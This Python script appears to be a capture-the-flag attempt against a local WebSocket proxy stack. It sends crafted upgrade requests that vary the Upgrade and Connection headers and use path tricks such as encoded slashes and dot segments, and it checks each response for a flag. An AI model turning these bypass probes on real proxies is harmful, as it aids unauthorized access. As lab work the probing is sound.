#!/usr/bin/env python3
from __future__ import annotations

import base64
import importlib.util
import json
import os
import socket
import time
from pathlib import Path


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "upgrade_header_differential_probe"


def load_base():
    base_path = ATTEMPT / "raw_upgrade_proxy_probe.py"
    spec = importlib.util.spec_from_file_location("raw_upgrade_base", base_path)
    if spec is None or spec.loader is None:
        raise RuntimeError("could not load raw upgrade base")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    mod.OUT = OUT
    mod.RUNTIME = OUT / "runtime"
    mod.SOCK = OUT / "sock" / "whws.sock"
    mod.NAME = "whcms-codex09-upgrade-header-diff"
    return mod


def read_available(sock: socket.socket, seconds: float = 1.0) -> bytes:
    sock.setblocking(False)
    deadline = time.time() + seconds
    chunks = []
    while time.time() < deadline:
        try:
            chunk = sock.recv(8192)
            if not chunk:
                break
            chunks.append(chunk)
        except BlockingIOError:
            time.sleep(0.04)
        except OSError:
            break
    sock.setblocking(True)
    return b"".join(chunks)


def build_headers(path: str, headers: list[tuple[str, str]]) -> bytes:
    lines = [f"GET {path} HTTP/1.1", "Host: 127.0.0.1"]
    lines.extend(f"{k}: {v}" for k, v in headers)
    lines.append("\r\n")
    return "\r\n".join(lines).encode()


def do_case(port: int, case: dict) -> dict:
    req = build_headers(case["path"], case["headers"])
    after = case.get("after", b"")
    pause = float(case.get("pause", 0.35))
    raw = b""
    try:
        with socket.create_connection(("127.0.0.1", port), timeout=4.0) as sock:
            sock.settimeout(4.0)
            sock.sendall(req)
            raw += read_available(sock, pause)
            if after:
                try:
                    sock.sendall(after)
                    raw += read_available(sock, 1.2)
                except OSError:
                    pass
    except OSError as exc:
        return {
            "label": case["label"],
            "path": case["path"],
            "headers": case["headers"],
            "error": repr(exc),
            "sent_after_len": len(after),
        }
    text = raw[:900].decode("utf-8", "replace")
    return {
        "label": case["label"],
        "path": case["path"],
        "headers": case["headers"],
        "sent_after_len": len(after),
        "raw_len": len(raw),
        "raw_hex": raw[:900].hex(),
        "raw_text": text,
        "has_101": b" 101 " in raw or b"101 Switching" in raw,
        "has_404": b"404 Not Found" in raw,
        "has_502": b"502 Bad Gateway" in raw,
        "has_ready": b'"type":"ready"' in raw,
        "has_auth_required": b"auth required" in raw,
        "has_not_allowed": b"not allowed" in raw,
        "has_flag": b"NHNC{" in raw or b"RAW_UPGRADE_LOCAL_FLAG" in raw,
        "empty": raw == b"",
    }


def main() -> int:
    base = load_base()
    base.prepare()
    port = base.free_port()
    proc = base.start_stack(port)
    nonce = f"codex09uph{int(time.time())}"
    key = base64.b64encode(os.urandom(16)).decode()
    key2 = base64.b64encode(os.urandom(16)).decode()
    framed_msg = base.ws_frame(json.dumps({"type": "message", "text": nonce}).encode())
    framed_proc = base.ws_frame(json.dumps({"type": "process", "folder": nonce}).encode())
    raw_proc = json.dumps({"type": "process", "folder": nonce}).encode() + b"\n"

    valid_ws_headers = [
        ("Connection", "Upgrade"),
        ("Upgrade", "websocket"),
        ("Sec-WebSocket-Key", key),
        ("Sec-WebSocket-Version", "13"),
    ]

    cases = [
        {"label": "control valid ws framed message", "path": "/ws", "headers": valid_ws_headers, "after": framed_msg},
        {"label": "control valid ws framed process", "path": "/ws", "headers": valid_ws_headers, "after": framed_proc},
        {"label": "mixed-case upgrade", "path": "/ws", "headers": [("Connection", "Upgrade"), ("Upgrade", "WebSocket"), ("Sec-WebSocket-Key", key2), ("Sec-WebSocket-Version", "13")], "after": framed_msg},
        {"label": "custom upgrade with valid ws fields", "path": "/ws", "headers": [("Connection", "Upgrade"), ("Upgrade", "whcms"), ("Sec-WebSocket-Key", key), ("Sec-WebSocket-Version", "13")], "after": framed_msg},
        {"label": "comma upgrade with valid ws fields", "path": "/ws", "headers": [("Connection", "Upgrade"), ("Upgrade", "websocket, whcms"), ("Sec-WebSocket-Key", key), ("Sec-WebSocket-Version", "13")], "after": framed_msg},
        {"label": "websocket missing key", "path": "/ws", "headers": [("Connection", "Upgrade"), ("Upgrade", "websocket"), ("Sec-WebSocket-Version", "13")], "after": framed_msg},
        {"label": "websocket invalid key", "path": "/ws", "headers": [("Connection", "Upgrade"), ("Upgrade", "websocket"), ("Sec-WebSocket-Key", "A"), ("Sec-WebSocket-Version", "13")], "after": framed_msg},
        {"label": "connection keepalive upgrade", "path": "/ws", "headers": [("Connection", "keep-alive, Upgrade"), ("Upgrade", "websocket"), ("Sec-WebSocket-Key", key), ("Sec-WebSocket-Version", "13")], "after": framed_msg},
        {"label": "no upgrade header normal get", "path": "/ws", "headers": [("Connection", "keep-alive")], "after": raw_proc},
        {"label": "prefix path ws slash", "path": "/ws/", "headers": valid_ws_headers, "after": framed_msg},
        {"label": "prefix path wsx", "path": "/wsx", "headers": valid_ws_headers, "after": framed_msg},
        {"label": "prefix path wss", "path": "/wss", "headers": valid_ws_headers, "after": framed_msg},
        {"label": "query path", "path": "/ws?debug=1", "headers": valid_ws_headers, "after": framed_msg},
        {"label": "encoded slash path", "path": "/ws%2fdebug", "headers": valid_ws_headers, "after": framed_msg},
        {"label": "dot segment path", "path": "/ws/../debug", "headers": valid_ws_headers, "after": framed_msg},
        {"label": "custom upgrade raw process", "path": "/ws", "headers": [("Connection", "Upgrade"), ("Upgrade", "whcms"), ("Sec-WebSocket-Key", key), ("Sec-WebSocket-Version", "13")], "after": raw_proc},
    ]
    try:
        base.wait_ready(proc, port)
        rows = [do_case(port, case) for case in cases]
        summary = {
            "nonce": nonce,
            "port": port,
            "case_count": len(rows),
            "accepted_101": [r["label"] for r in rows if r.get("has_101")],
            "ready_labels": [r["label"] for r in rows if r.get("has_ready")],
            "auth_required_labels": [r["label"] for r in rows if r.get("has_auth_required")],
            "not_allowed_labels": [r["label"] for r in rows if r.get("has_not_allowed")],
            "empty_labels": [r["label"] for r in rows if r.get("empty")],
            "flag_labels": [r["label"] for r in rows if r.get("has_flag")],
            "rows": rows,
        }
        (OUT / "report.json").write_text(json.dumps({"summary": summary, "rows": rows}, indent=2) + "\n")
        (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
        print(json.dumps(summary, indent=2))
    finally:
        base.run(["docker", "rm", "-f", base.NAME], timeout=20)
        try:
            proc.wait(timeout=10)
        except Exception:
            proc.kill()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
